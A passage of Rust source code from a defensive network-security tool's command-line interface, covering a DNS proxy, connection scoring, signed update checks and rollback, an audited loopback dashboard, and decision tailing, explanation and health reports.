        println!("inference runs:");
        for run in runs {
            println!(
                "  {:<28} {}",
                run["model_id"].as_str().unwrap_or("?"),
                if run["ok"].as_bool().unwrap_or(false) {
                    format!(
                        "label {}  positive {:.3}  {}us",
                        run["label"].as_str().unwrap_or("-"),
                        run["risk"].as_f64().unwrap_or(0.0),
                        run["latency_us"].as_u64().unwrap_or(0)
                    )
                } else {
                    format!("failed: {}", run["error"].as_str().unwrap_or("unknown"))
                }
            );
        }
    }
    Ok(EXIT_OK)
}

/// A neutral, correctly shaped input for one model, used only to prove it runs.
fn neutral_feeds(model_id: &str) -> Option<securitai_nexus::Feeds> {
    let first = model_id.chars().next()?;
    match first {
        'A' => Some(securitai_nexus::Feeds::Features {
            width: 97,
            values: vec![0.0; 97],
        }),
        'B' => Some(securitai_nexus::Feeds::Sequence {
            time: 16,
            width: 12,
            values: vec![0.0; 16 * 12],
        }),
        'C' => {
            let width = if model_id.contains("unsw") { 26 } else { 24 };
            Some(securitai_nexus::Feeds::Features {
                width,
                values: vec![0.0; width],
            })
        }
        'D' => Some(securitai_nexus::Feeds::Tokens {
            values: vec![0; 32],
        }),
        'E' => {
            let width = if model_id.ends_with("hdfs") { 5 } else { 17 };
            Some(securitai_nexus::Feeds::Graph {
                x_width: width,
                x: vec![0.0; width * 2],
                src: vec![0, 0],
                dst: vec![0, 1],
                weight: vec![1.0, 1.0],
            })
        }
        _ => None,
    }
}

/// UTC timestamp without pulling in a date library.
fn chrono_like(millis: i64) -> String {
    let seconds = millis.div_euclid(1000);
    let days = seconds.div_euclid(86_400);
    let time = seconds.rem_euclid(86_400);
    let (year, month, day) = civil_from_days(days);
    format!(
        "{year:04}-{month:02}-{day:02} {:02}:{:02}:{:02}Z",
        time / 3600,
        (time % 3600) / 60,
        time % 60
    )
}

/// Howard Hinnant's days-from-civil, inverted.
fn civil_from_days(days: i64) -> (i64, u32, u32) {
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let year = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let month = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if month <= 2 { year + 1 } else { year }, month, day)
}

async fn handle_net(
    db: Option<&Path>,
    command: NetCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        NetCommand::Dns {
            listen,
            upstream,
            duration,
        } => {
            let engine = Arc::new(open_engine(db)?);
            let handle = DnsProxy::spawn(engine, DnsProxyConfig::new(listen, upstream)).await?;
            if !json {
                println!("dns proxy listening on {} -> {upstream}", handle.local_addr);
                println!("only clients configured to use this resolver are protected");
            }
            if duration == 0 {
                std::future::pending::<()>().await;
            } else {
                tokio::time::sleep(Duration::from_secs(duration)).await;
            }
            let stats = handle.stats();
            handle.shutdown().await;
            if json {
                println!("{}", serde_json::to_string_pretty(&stats)?);
            } else {
                println!(
                    "queries {}  forwarded {}  blocked {}  failed {}",
                    stats.queries, stats.forwarded, stats.blocked, stats.failed
                );
            }
            Ok(EXIT_OK)
        }
        NetCommand::Connections { limit, scan } => {
            let connections =
                collect_connections().map_err(|error| boxed_error(error.to_string()))?;
            let engine = if scan { Some(open_engine(db)?) } else { None };
            let mut rows = Vec::new();
            for connection in connections.iter().take(limit) {
                let decision = match &engine {
                    Some(engine) => {
                        let event = SecurityEvent::new(
                            securitai_core::EventSource::Network,
                            securitai_core::EventType::NetworkConnection,
                        )
                        .with_feature("protocol", connection.protocol.clone())
                        .with_feature("local_address", connection.local_address.clone())
                        .with_feature("local_port", connection.local_port as i64)
                        .with_feature("remote_address", connection.remote_address.clone())
                        .with_feature("remote_port", connection.remote_port as i64)
                        .with_feature("state", connection.state.clone());
                        let evaluated = engine.evaluate(&event)?;
                        Some((
                            evaluated.decision().as_str().to_string(),
                            evaluated.assessment.risk_score,
                        ))
                    }
                    None => None,
                };
                rows.push((connection.clone(), decision));
            }
            if json {
                let payload: Vec<serde_json::Value> = rows
                    .iter()
                    .map(|(connection, decision)| {
                        serde_json::json!({
                            "connection": connection,
                            "decision": decision.as_ref().map(|(decision, _)| decision),
                            "risk": decision.as_ref().map(|(_, risk)| risk),
                        })
                    })
                    .collect();
                println!("{}", serde_json::to_string_pretty(&payload)?);
            } else if rows.is_empty() {
                println!("no tcp connections visible");
            } else {
                for (connection, decision) in &rows {
                    let suffix = match decision {
                        Some((decision, risk)) => format!("  {decision} (risk {risk:.1})"),
                        None => String::new(),
                    };
                    println!(
                        "{}  {}:{} -> {}:{}  {}{}",
                        connection.protocol,
                        connection.local_address,
                        connection.local_port,
                        connection.remote_address,
                        connection.remote_port,
                        connection.state,
                        suffix
                    );
                }
            }
            Ok(EXIT_OK)
        }
    }
}

fn handle_update(command: UpdateCommand, json: bool) -> Result<u8, Box<dyn std::error::Error>> {
    let public_key = securitai_update::active_update_public_key_hex();
    match command {
        UpdateCommand::Check { manifest } => {
            let verified = securitai_update::verify_manifest_file(&manifest, &public_key)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&verified)?);
            } else {
                println!(
                    "manifest ok  version {}  channel {}  published {}",
                    verified.version,
                    verified.channel,
                    time::format_rfc3339_millis(verified.published_at)
                );
                for artifact in &verified.artifacts {
                    println!(
                        "  {:<24} {:<8} {}",
                        artifact.target, artifact.version, artifact.sha256
                    );
                }
                if securitai_update::uses_development_key() {
                    println!(
                        "warning: verified with the development key; set SECURITAI_UPDATE_PUBKEY for a release build"
                    );
                }
            }
            Ok(EXIT_OK)
        }
        UpdateCommand::Apply {
            manifest,
            artifact,
            target,
            current,
        } => {
            let verified = securitai_update::verify_manifest_file(&manifest, &public_key)?;
            let entry = securitai_update::artifact_for(&verified, &target)?;
            securitai_update::verify_staged_file(entry, &artifact)?;
            let outcome = securitai_update::apply(&artifact, &current)?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({
                        "applied": verified.version,
                        "current": outcome.current.display().to_string(),
                        "backup": outcome.backup.display().to_string(),
                    })
                );
            } else {
                println!(
                    "applied {} to {} (previous binary kept at {})",
                    verified.version,
                    outcome.current.display(),
                    outcome.backup.display()
                );
            }
            Ok(EXIT_OK)
        }
        UpdateCommand::Rollback { current } => {
            let restored = securitai_update::rollback(&current)?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({ "restored": restored.display().to_string() })
                );
            } else {
                println!("restored previous binary at {}", restored.display());
            }
            Ok(EXIT_OK)
        }
        UpdateCommand::SignDev {
            artifact,
            version,
            target,
            out,
            dev_key,
        } => {
            if !dev_key {
                return Err(boxed_error(
                    "refusing to sign with the development key; pass --dev-key to confirm this manifest is for testing only",
                ));
            }
            let sha256 = securitai_core::hash::sha256_file(&artifact)?;
            let size_bytes = std::fs::metadata(&artifact)?.len();
            let manifest = securitai_update::UpdateManifest {
                manifest_version: securitai_update::MANIFEST_VERSION,
                version: version.clone(),
                channel: "dev".to_string(),
                published_at: time::now_millis(),
                notes: "development manifest".to_string(),
                artifacts: vec![securitai_update::Artifact {
                    target,
                    version,
                    sha256,
                    file_name: artifact
                        .file_name()
                        .map(|name| name.to_string_lossy().into_owned())
                        .unwrap_or_else(|| "securitai".to_string()),
                    size_bytes,
                }],
            };
            let signed = securitai_update::UpdateSigner::development().sign(manifest);
            std::fs::write(&out, serde_json::to_string_pretty(&signed)?)?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({ "path": out.display().to_string(), "public_key": public_key })
                );
            } else {
                println!("wrote development manifest to {}", out.display());
                println!("warning: the development update key must never sign a real release");
            }
            Ok(EXIT_OK)
        }
    }
}

async fn handle_dashboard(
    db: Option<&Path>,
    command: DashboardCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        DashboardCommand::Run { listen, duration } => {
            let engine = Arc::new(open_engine(db)?);
            let token = load_or_create_token(&engine.config().data_dir)?;
            let dashboard = Arc::new(Dashboard::new(engine, DashboardConfig::new(listen, token)));
            let handle = dashboard.bind().await?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({
                        "url": handle.url(),
                        "listen": handle.local_addr.to_string(),
                    })
                );
            } else {
                println!("dashboard (loopback only: read views plus the CLI control plane)");
                println!("open {}", handle.url());
                println!("the token is in the URL fragment; it is not sent to the server");
                println!(
                    "actions need the X-Securitai-Csrf header and are recorded in the audit chain"
                );
            }
            if duration == 0 {
                std::future::pending::<()>().await;
            } else {
                tokio::time::sleep(Duration::from_secs(duration)).await;
            }
            let requests = handle.requests();
            handle.shutdown().await;
            if !json {
                println!("served {requests} requests");
            }
            Ok(EXIT_OK)
        }
        DashboardCommand::Tail {
            limit,
            interval_ms,
            duration,
            protocols,
            decisions,
            after,
            checkpoint,
            health,
            format,
            color,
            group_window_ms,
            status_every_ms,
            timeline_gap_ms,
            quiet,
            alerts_only,
            no_summary,
        } => {
            // Tail only reads decisions. Opening the engine would load the AI,
            // NEXUS and policy state and append an `engine.start` audit row,
            // none of which a read-only follower needs.
            let storage = open_storage(db)?;
            let limit = limit.clamp(1, 200);
            let interval = Duration::from_millis(interval_ms.max(200));
            let started = tokio::time::Instant::now();
            let filter = DecisionFilter {
                protocols: normalize_protocols(&protocols)?,
                decisions: normalize_decisions(&decisions)?,
            };
            let _checkpoint_lock = match checkpoint.as_deref() {
                Some(path) => Some(lock_checkpoint(path)?),
                None => None,
            };
            let checkpoint_state = match checkpoint.as_deref() {
                Some(path) => read_checkpoint(path)?,
                None => None,
            };
            let explicit_after = match after.as_deref() {
                Some(raw) => Some(
                    raw.parse::<DecisionCursor>()
                        .map_err(|error| boxed_error(error.to_string()))?,
                ),
                None => None,
            };
            if checkpoint_state.is_some() && explicit_after.is_some() {
                return Err(boxed_error(
                    "use --after or an existing --checkpoint, not both",
                ));
            }
            if let Some(state) = &checkpoint_state {
                if state.version == 0
                    && (!filter.protocols.is_empty() || !filter.decisions.is_empty())
                {
                    return Err(boxed_error(format!(
                        "checkpoint {} predates filter metadata; remove it or use a new --checkpoint for protocol={:?} decision={:?}",
                        checkpoint
                            .as_deref()
                            .map(|path| path.display().to_string())
                            .unwrap_or_default(),
                        filter.protocols,
                        filter.decisions
                    )));
                }
                if !filter_scope_covers(&state.protocols, &filter.protocols)
                    || !filter_scope_covers(&state.decisions, &filter.decisions)
                {
                    return Err(boxed_error(format!(
                        "checkpoint {} covers protocol={:?} decision={:?}, but this tail asks for protocol={:?} decision={:?}; use a new checkpoint or --after",
                        checkpoint
                            .as_deref()
                            .map(|path| path.display().to_string())
                            .unwrap_or_default(),
                        state.protocols,
                        state.decisions,
                        filter.protocols,
                        filter.decisions
                    )));
                }
            }
            let checkpoint_coverage = checkpoint_state
                .as_ref()
                .map(|state| (state.protocols.clone(), state.decisions.clone()))
                .unwrap_or_else(|| (filter.protocols.clone(), filter.decisions.clone()));
            let mut cursor = checkpoint_state
                .as_ref()
                .map(|state| state.cursor)
                .or(explicit_after);
            let mut last_written_cursor = checkpoint_state.as_ref().map(|state| state.cursor);
            let mut previous_mac = checkpoint_state
                .as_ref()
                .and_then(|state| state.mac.clone());
            let mut previous_cursor = checkpoint_state.as_ref().map(|state| state.cursor);
            let visibility = if alerts_only {
                TailVisibility::AlertsOnly
            } else if quiet {
                TailVisibility::Quiet
            } else {
                TailVisibility::All
            };
            let render = TailRender::resolve(format, color, visibility);
            let mut session = TailSession::default();
            let mut last_status = tokio::time::Instant::now();
            let mut announced_waiting = false;
            let mut last_visible_at: Option<i64> = None;
            let filter_label = format!(
                "protocol={} decision={}",
                if filter.protocols.is_empty() {
                    "all".to_string()
                } else {
                    filter.protocols.join(",")
                },
                if filter.decisions.is_empty() {
                    "all".to_string()
                } else {
                    filter.decisions.join(",")
                }
            );
            let screen_mode = !json && render.format == ResolvedTailFormat::Htop;
            if !json && !screen_mode {
                let header = format!(
                    "SECURITAI TAIL  poll {}ms  filter {filter_label}  format={}",
                    interval.as_millis(),
                    render.format.label()
                );
                print_wrapped(&header, render.width);
                if visibility != TailVisibility::All
                    || group_window_ms != 5000
                    || timeline_gap_ms != 60000
                {
                    let mut parts = Vec::new();
                    if visibility != TailVisibility::All {
                        parts.push(format!("mode {}", visibility.label()));
                    }
                    if group_window_ms != 5000 {
                        parts.push(format!("group {group_window_ms}ms"));
                    }
                    if timeline_gap_ms != 60000 {
                        parts.push(format!("timeline {timeline_gap_ms}ms"));
                    }
                    print_wrapped(&parts.join("  "), render.width);
                }
                if render.tty {
                    println!("Ctrl-C to stop");
                }
                if let Some(path) = checkpoint.as_deref() {
                    print_wrapped(
                        &format!(
                            "checkpoint {}{}",
                            path.display(),
                            cursor
                                .map(|cursor| format!(" (resume at {cursor})"))
                                .unwrap_or_default()
                        ),
                        render.width,
                    );
                    print_wrapped(
                        &format!(
                            "checkpoint scope protocol={} decision={}",
                            if checkpoint_coverage.0.is_empty() {
                                "all".to_string()
                            } else {
                                checkpoint_coverage.0.join(",")
                            },
                            if checkpoint_coverage.1.is_empty() {
                                "all".to_string()
                            } else {
                                checkpoint_coverage.1.join(",")
                            }
                        ),
                        render.width,
                    );
                }
            }
            let mut screen_state = if screen_mode {
                Some(TailScreenState::new(limit))
            } else {
                None
            };
            let mut screen_guard = if screen_mode && render.tty {
                Some(TailScreenGuard::enter())
            } else {
                None
            };
            let mut seen = std::collections::HashSet::new();
            loop {
                let rows = match cursor {
                    Some(cursor) => storage.decisions_after(cursor, limit, &filter)?,
                    None => {
                        let mut rows = storage.latest_decisions(limit, &filter)?;
                        rows.reverse();
                        rows
                    }
                };
                let batch_rows = rows.len();
                let mut batch_cursor = cursor;
                let mut batch = Vec::new();
                for row in rows {
                    if let Ok(next) = row.cursor.parse::<DecisionCursor>() {
                        batch_cursor = Some(next);
                    }
                    if seen.insert(row.detection_id.clone()) {
                        session.record(&row);
                        if json {
                            println!("{}", serde_json::to_string(&row)?);
                        } else {
                            batch.push(row);
                        }
                    }
                }
                if let Some(screen) = screen_state.as_mut() {
                    screen.record_batch(&storage, &batch)?;
                }
                if !json && !screen_mode {
                    let mut printed = false;
                    for group in group_tail_rows(batch, group_window_ms) {
                        let first_at = group.first().map(|row| row.decided_at);
                        let visible = group
                            .first()
                            .map(|row| render.visible(row.decision))
                            .unwrap_or(false);
                        if visible
                            && render.tty
                            && timeline_gap_ms > 0
                            && last_visible_at.is_some_and(|previous| {
                                first_at.is_some_and(|first_at| {
                                    first_at.saturating_sub(previous)
                                        > timeline_gap_ms.min(i64::MAX as u64) as i64
                                })
                            })
                        {
                            print_tail_divider(first_at.unwrap_or_default(), render.width);
                        }
                        if print_tail_group(&group, &render) {
                            printed = true;
                            last_visible_at = group.last().map(|row| row.decided_at);
                        }
                    }
                    if printed {
                        announced_waiting = true;
                    } else if !announced_waiting {
                        print_wrapped("waiting for decisions...", render.width);
                        announced_waiting = true;
                    }
                }
                cursor = batch_cursor;
                if let (Some(path), Some(cursor)) = (checkpoint.as_deref(), cursor) {
                    if last_written_cursor != Some(cursor) {
                        let written = write_checkpoint(
                            path,
                            &TailCheckpoint {
                                version: 2,
                                cursor,
                                protocols: checkpoint_coverage.0.clone(),
                                decisions: checkpoint_coverage.1.clone(),
                                previous_cursor,
                                mac: None,
                                previous: previous_mac.clone(),
                            },
                        )?;
                        previous_mac = written.mac;
                        previous_cursor = Some(cursor);
                        last_written_cursor = Some(cursor);
                    }
                }
                if health {
                    let checkpoint_age_ms = checkpoint.as_deref().and_then(file_age_ms);
                    let db_bytes = storage
                        .path()
                        .metadata()
                        .ok()
                        .map(|metadata| metadata.len());
                    eprintln!(
                        "{}",
                        serde_json::json!({
                            "event": "tail_health",
                            "checked_at": time::now_millis(),
                            "cursor": cursor.map(|cursor| cursor.to_string()),
                            "last_decision_at": cursor.map(|cursor| cursor.decided_at),
                            "cursor_age_ms": cursor
                                .map(|cursor| time::now_millis().saturating_sub(cursor.decided_at) as u64),
                            "batch_rows": batch_rows,
                            "db_bytes": db_bytes,
                            "checkpoint_age_ms": checkpoint_age_ms,
                            "checkpoint": checkpoint
                                .as_deref()
                                .map(|path| path.display().to_string()),
                            "filter": {
                                "protocols": filter.protocols.clone(),
                                "decisions": filter.decisions.clone(),
                            },
                        })
                    );
                }
                if !json
                    && render.show_status()
                    && status_every_ms > 0
                    && last_status.elapsed() >= Duration::from_millis(status_every_ms)
                {
                    print_tail_status(&mut session, cursor, render.width);
                    last_status = tokio::time::Instant::now();
                }
                if let Some(screen) = screen_state.as_ref() {
                    let lines = render_tail_screen(
                        screen,
                        &session,
                        cursor,
                        &render,
                        interval,
                        started.elapsed(),
                        &filter_label,
                        checkpoint.as_deref(),
                    );
                    draw_tail_screen(&lines, render.tty);
                }
                if duration > 0 && started.elapsed() >= Duration::from_secs(duration) {
                    break;
                }
                tokio::select! {
                    _ = tokio::time::sleep(interval) => {}
                    _ = tokio::signal::ctrl_c() => break,
                }
            }
            drop(screen_guard.take());
            if !json && !no_summary {
                print_wrapped(
                    &format!("-- {}", session.summary(started.elapsed())),
                    render.width,
                );
            }
            Ok(EXIT_OK)
        }
        DashboardCommand::Explain {
            detection_id,
            counterfactual,
        } => {
            if counterfactual {
                let engine = open_engine(db)?;
                ops::explain_counterfactual(&engine, &detection_id, json)
            } else {
                handle_explain(db, &detection_id, json)
            }
        }
        DashboardCommand::Doctor { checkpoint } => handle_doctor(db, checkpoint.as_deref(), json),
        DashboardCommand::Snapshot { limit } => {
            let engine = open_engine(db)?;
            let status = engine.status()?;
            let storage = engine.storage();
            let overview = storage.transaction_overview()?;
            let protocol_overview = storage.decision_overview_by_protocol()?;
            let event_observed = protocol_total(&protocol_overview, "observed");
            let event_allowed = protocol_total(&protocol_overview, "allowed");
            let event_held = protocol_total(&protocol_overview, "held");
            let event_blocked = protocol_total(&protocol_overview, "blocked");
            let event_uninspected = protocol_total(&protocol_overview, "uninspected");
            let rows =
                storage.list_transactions(limit.clamp(1, 200), &TransactionFilter::default())?;

            let total = overview["transactions"].as_u64().unwrap_or(0);
            let blocked = overview["blocked"].as_u64().unwrap_or(0);
            let held = overview["held"].as_u64().unwrap_or(0);
            let uninspected = overview["tunneled"].as_u64().unwrap_or(0);
            let not_blocked = total.saturating_sub(blocked);

            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "status": status,
                        "events": {
                            "observed": event_observed,
                            "allowed": event_allowed,
                            "held": event_held,
                            "blocked": event_blocked,
                            "uninspected": event_uninspected,
                        },
                        "events_note": "stored event decisions; status.evaluated is this process session only",
                        "http_flows": {
                            "observed": total,
                            "blocked": blocked,
                            "held": held,
                            "uninspected": uninspected,
                            "not_blocked": not_blocked,
                            "stored_bodies": overview["stored_bodies"].as_u64().unwrap_or(0),
                        },
                        "http_flows_note": "HTTP transactions only; TCP, DNS and SMB event decisions are in protocols",
                        "protocols": protocol_overview,
                        "protocols_note": "observed counts stored events; uninspected means no detection or analysis partial/failed",
                        "recent": rows,
                    }))?
                );
            } else {
                let mut allowed = 0usize;
                let mut recent_held = 0usize;
                let mut recent_blocked = 0usize;
                let mut recent_uninspected = 0usize;
                let mut failed = 0usize;
                let mut open = 0usize;
                for row in &rows {
                    match traffic_state(row) {
                        TrafficState::Allowed => allowed += 1,
                        TrafficState::Held => recent_held += 1,
                        TrafficState::Blocked => recent_blocked += 1,
                        TrafficState::Uninspected => recent_uninspected += 1,
                        TrafficState::Failed => failed += 1,
                        TrafficState::Open => open += 1,
                    }
                }

                println!("SECURITAI SNAPSHOT");
                println!(
                    "{:<12}{} ({})",
                    "enforcement", status.enforcement, status.enforcement_note
                );
                println!("{:<12}{}", "tier", status.tier);
                println!("{:<12}{}", "analysis", status.analysis_sources.join("+"));
                println!(
                    "{:<12}observed {}  blocked {}  held {}  allowed {}  uninspected {}",
                    "events",
                    event_observed,
                    event_blocked,
                    event_held,
                    event_allowed,
                    event_uninspected
                );
                println!(
                    "{:<12}total {}  blocked {}  held {}  not blocked {}",
                    "HTTP flows", total, blocked, held, not_blocked
                );
                println!(
                    "{:<12}uninspected (tunneled) {}  stored bodies {}",
                    "",
                    uninspected,
                    overview["stored_bodies"].as_u64().unwrap_or(0)
                );
                println!(
                    "{:<12}HTTP transactions only; TCP/DNS/SMB are not included",
                    ""
                );
                println!(
                    "{:<12}not-blocked includes held and uninspected; it does not mean allowed",
                    ""
                );
                println!();
                println!("protocols   observed/blocked/held/uninspected event decisions");
                println!(
                    "{:<8}  {:>9}  {:>8}  {:>5}  {:>6}  {:>11}  {:>13}",
                    "PROTOCOL",
                    "OBSERVED",
                    "ALLOWED",
                    "HOLD",
                    "BLOCK",
                    "NOT BLOCKED",
                    "UNINSPECTED"
                );
                for protocol in ["HTTP", "TCP", "DNS", "SMB", "OTHER"] {
                    let observed = protocol_count(&protocol_overview, protocol, "observed");
                    let blocked = protocol_count(&protocol_overview, protocol, "blocked");
                    println!(
                        "{:<8}  {:>9}  {:>8}  {:>5}  {:>6}  {:>11}  {:>13}",
                        protocol,
                        observed,
                        protocol_count(&protocol_overview, protocol, "allowed"),
                        protocol_count(&protocol_overview, protocol, "held"),
                        blocked,
                        observed.saturating_sub(blocked),
                        protocol_count(&protocol_overview, protocol, "uninspected")
                    );
                }
                println!(
                    "{:<8} uninspected = no detection or analysis partial/failed; OTHER = endpoint/behaviour",
                    ""
                );
                println!();
                if rows.is_empty() {
                    println!("recent       no transactions recorded yet");
                } else {
                    println!(
                        "recent       {} row(s): allowed {}  held {}  blocked {}  uninspected {}  failed {}  open {}",
                        rows.len(),
                        allowed,
                        recent_held,
                        recent_blocked,
                        recent_uninspected,
                        failed,
                        open
                    );
                    println!(
                        "{:<19}  {:<11}  {:<14}  {:<14}  {:>6}  {}",
                        "STARTED", "STATE", "REQUEST", "RESPONSE", "RISK", "DESTINATION"
                    );
                    for row in &rows {
                        println!(
                            "{:<19}  {:<11}  {:<14}  {:<14}  {:>6.1}  {}:{} [{}]",
                            chrono_like(row.started_at),
                            traffic_state(row).label(),
                            row.request_decision
                                .as_ref()
                                .map(|decision| decision.as_str())
                                .unwrap_or("-"),
                            row.response_decision
                                .as_ref()
                                .map(|decision| decision.as_str())
                                .unwrap_or("-"),
                            row.request_risk.unwrap_or(0.0),
                            row.host,
                            row.port,
                            row.status
                        );
                    }
                }
            }
            Ok(EXIT_OK)
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TrafficState {
    Allowed,
    Held,
    Blocked,
    Uninspected,
    Failed,
    Open,
}

impl TrafficState {
    fn label(self) -> &'static str {
        match self {
            TrafficState::Allowed => "ALLOW",
            TrafficState::Held => "HOLD",
            TrafficState::Blocked => "BLOCK",
            TrafficState::Uninspected => "UNINSPECTED",
            TrafficState::Failed => "FAILED",
            TrafficState::Open => "OPEN",
        }
    }
}

/// The effective state of one transaction. A block always wins, but a hold and
/// a tunnel are not blocks: both are forwarded or unobserved, and neither is
/// proof that the traffic was safe.
fn traffic_state(row: &TransactionRecord) -> TrafficState {
    let request = row.request_decision;
    let response = row.response_decision;
    if matches!(request, Some(PolicyDecision::Block))
        || matches!(response, Some(PolicyDecision::Block))
    {
        TrafficState::Blocked
    } else if matches!(request, Some(PolicyDecision::Hold))
        || matches!(response, Some(PolicyDecision::Hold))
    {
        TrafficState::Held
    } else if row.status == "error" || row.error.is_some() {
        TrafficState::Failed
    } else if row.tls_mode == "tunnel" || row.status == "tunneled" {
        TrafficState::Uninspected
    } else if row.status == "open" {
        TrafficState::Open
    } else {
        TrafficState::Allowed
    }
}

fn protocol_count(overview: &serde_json::Value, protocol: &str, field: &str) -> u64 {
    overview
        .get(protocol)
        .and_then(|value| value.get(field))
        .and_then(serde_json::Value::as_u64)
        .unwrap_or(0)
}

fn protocol_total(overview: &serde_json::Value, field: &str) -> u64 {
    ["HTTP", "TCP", "DNS", "SMB", "OTHER"]
        .iter()
        .map(|protocol| protocol_count(overview, protocol, field))
        .sum()
}

fn handle_explain(
    db: Option<&Path>,
    detection_id: &str,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let storage = open_storage(db)?;
    let explanation: DecisionExplanation = storage.explain_decision(detection_id)?;
    if json {
        println!("{}", serde_json::to_string_pretty(&explanation)?);
        return Ok(EXIT_OK);
    }
    let detection = &explanation.detection;
    println!("detection     {}", detection.detection_id);
    println!(
        "event         {} ({})",
        explanation.event.summary(),
        explanation.event.event_id
    );
    println!("type          {}", explanation.event.event_type.as_str());
    println!(
        "decided       {}",
        time::format_rfc3339_millis(detection.decided_at)
    );
    println!("decision      {}", detection.decision.as_str());
    println!("risk          {:.1}", detection.risk_score);
    println!(
        "confidence    {:.2}  uncertainty {:.2}",
        detection.confidence, detection.uncertainty
    );
    println!(
        "analysis      {} via {}@{}",
        detection.analysis_status.as_str(),
        detection.analysis_source,
        if detection.analysis_failure {
            "failed"
        } else {
            "ok"
        }
    );
    println!(
        "rules         {}",
        if detection.matched_rule_ids.is_empty() {
            "none".to_string()
        } else {
            detection.matched_rule_ids.join(",")
        }
    );
    println!("reason        {}", detection.reason);
    if detection.evidence.is_empty() {
        println!("evidence      none");
    } else {
        println!("evidence      {} item(s)", detection.evidence.len());
        for evidence in &detection.evidence {
            println!(
                "  {:<24} {:.2}  {}",
                evidence.origin, evidence.weight, evidence.detail
            );
        }
    }
    if explanation.audit.is_empty() {
        println!("audit         none (only restrictive decisions are audited)");
    } else {
        println!("audit         {} entr(ies)", explanation.audit.len());
        for entry in &explanation.audit {
            println!(
                "  {}  {:<24} {:<9} {}",
                time::format_rfc3339_millis(entry.timestamp),
                entry.action,
                entry.outcome,
                entry.detail.as_deref().unwrap_or("")
            );
        }
    }
    Ok(EXIT_OK)
}

fn handle_doctor(
    db: Option<&Path>,
    checkpoint: Option<&Path>,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let storage = open_storage(db)?;
    let integrity = storage.integrity_check()?;
    let audit = storage.verify_audit_chain()?;
    let schema_version = storage.schema_version()?;
    let stats = storage.stats()?;
    let latest = storage.latest_decisions(1, &DecisionFilter::default())?;
    let last = latest.first();
    let checkpoint_health = if let Some(path) = checkpoint {
        let age = file_age_ms(path);
        let lock = if lock_checkpoint(path).is_ok() {
            "free"
        } else {
            "in use"
        };
        match read_checkpoint(path) {
            Ok(Some(state)) => serde_json::json!({
                "path": path.display().to_string(),
                "present": true,
                "version": state.version,
                "cursor": state.cursor.to_string(),
                "protocols": state.protocols,
                "decisions": state.decisions,
                "signed": state.mac.is_some(),
                "age_ms": age,
                "lock": lock,
            }),
            Ok(None) => serde_json::json!({
                "path": path.display().to_string(),
                "present": false,
                "age_ms": serde_json::Value::Null,
                "lock": lock,
            }),
            Err(error) => serde_json::json!({
                "path": path.display().to_string(),
                "present": true,
                "error": error.to_string(),
                "age_ms": age,
                "lock": lock,
            }),
        }
    } else {
        serde_json::Value::Null
    };

    if json {
        println!(
            "{}",
            serde_json::to_string_pretty(&serde_json::json!({
                "integrity": integrity,
                "schema_version": schema_version,
                "audit": audit,
                "mode": "read-only storage; engine queue is not opened",
                "checkpoint": checkpoint_health,
                "last_decision": last,
                "stats": stats,
            }))?
        );
        return Ok(EXIT_OK);
    }

    println!("integrity        {integrity}");
    println!("schema version   {schema_version}");
    println!(
        "audit chain      {} entries, {}",
        audit.entries,
        if audit.valid { "verified" } else { "BROKEN" }
    );
    println!("audit head pin   {}", audit.pin.summary());
    println!(
        "stats            events {}, detections {}, analysis failures {}, quarantined {}",
        stats.events, stats.detections, stats.analysis_failures, stats.quarantined
    );
    if let Some(last) = last {
        println!(
            "last decision    {}  {:<12} {:<6} {}",
            time::format_rfc3339_millis(last.decided_at),
            last.decision.as_str(),
            last.protocol,
            last.summary
        );
        println!(
            "last age         {}ms",
            time::now_millis().saturating_sub(last.decided_at)
        );
    } else {
        println!("last decision    none recorded");
    }
    match checkpoint_health {
        serde_json::Value::Null => println!("checkpoint       not requested"),
        value => {
            println!(
                "checkpoint       {}",
                serde_json::to_string(&value).unwrap_or_else(|_| "invalid".to_string())
            );
        }
    }
    Ok(EXIT_OK)
}

#[derive(serde::Serialize)]
struct ZeroDayStageProbability {
    stage: String,
    probability: f64,
}

#[derive(serde::Serialize)]
struct ZeroDayScoreReport<'a> {
    analyzer: &'static str,
    model_version: &'a str,
    trained_at: Option<&'a str>,
    event_id: String,
    event_type: &'a str,
    applies: bool,
    threshold: f64,
    threshold_margin: f64,
    attack_probability: f64,
    sparse_attack_probability: f64,
    dense_attack_probability: f64,
    matched_features: usize,
    document_bytes: usize,
    predicted_stage: String,
    stage_source: &'static str,
    stage_source_probability: f64,
    positive: bool,
    stage_probabilities: Vec<ZeroDayStageProbability>,
}

fn load_zeroday_score_event(path: &Path) -> Result<SecurityEvent, Box<dyn std::error::Error>> {
    let raw = std::fs::read_to_string(path).map_err(|error| {
        boxed_error(format!(
            "cannot read event file {}: {error}",
            path.display()
        ))
    })?;
    let parsed: serde_json::Value = serde_json::from_str(&raw)
        .map_err(|error| boxed_error(format!("invalid JSON in {}: {error}", path.display())))?;
    let value = parsed.get("event").cloned().unwrap_or(parsed);
    let event: SecurityEvent = serde_json::from_value(value)
        .map_err(|error| boxed_error(format!("not a security event: {error}")))?;
    securitai_core::validate_event(&event)?;
    Ok(event)
}

fn build_zeroday_score_report<'a>(
    analyzer: &'a securitai_ai::ZeroDayAnalyzer,
    event: &SecurityEvent,
) -> ZeroDayScoreReport<'a> {
    let applies = securitai_ai::zeroday::applies_to(event);
    let score = analyzer.score_details(event);
    let threshold = analyzer.threshold();
    let positive = applies && score.attack_probability >= threshold;
    ZeroDayScoreReport {
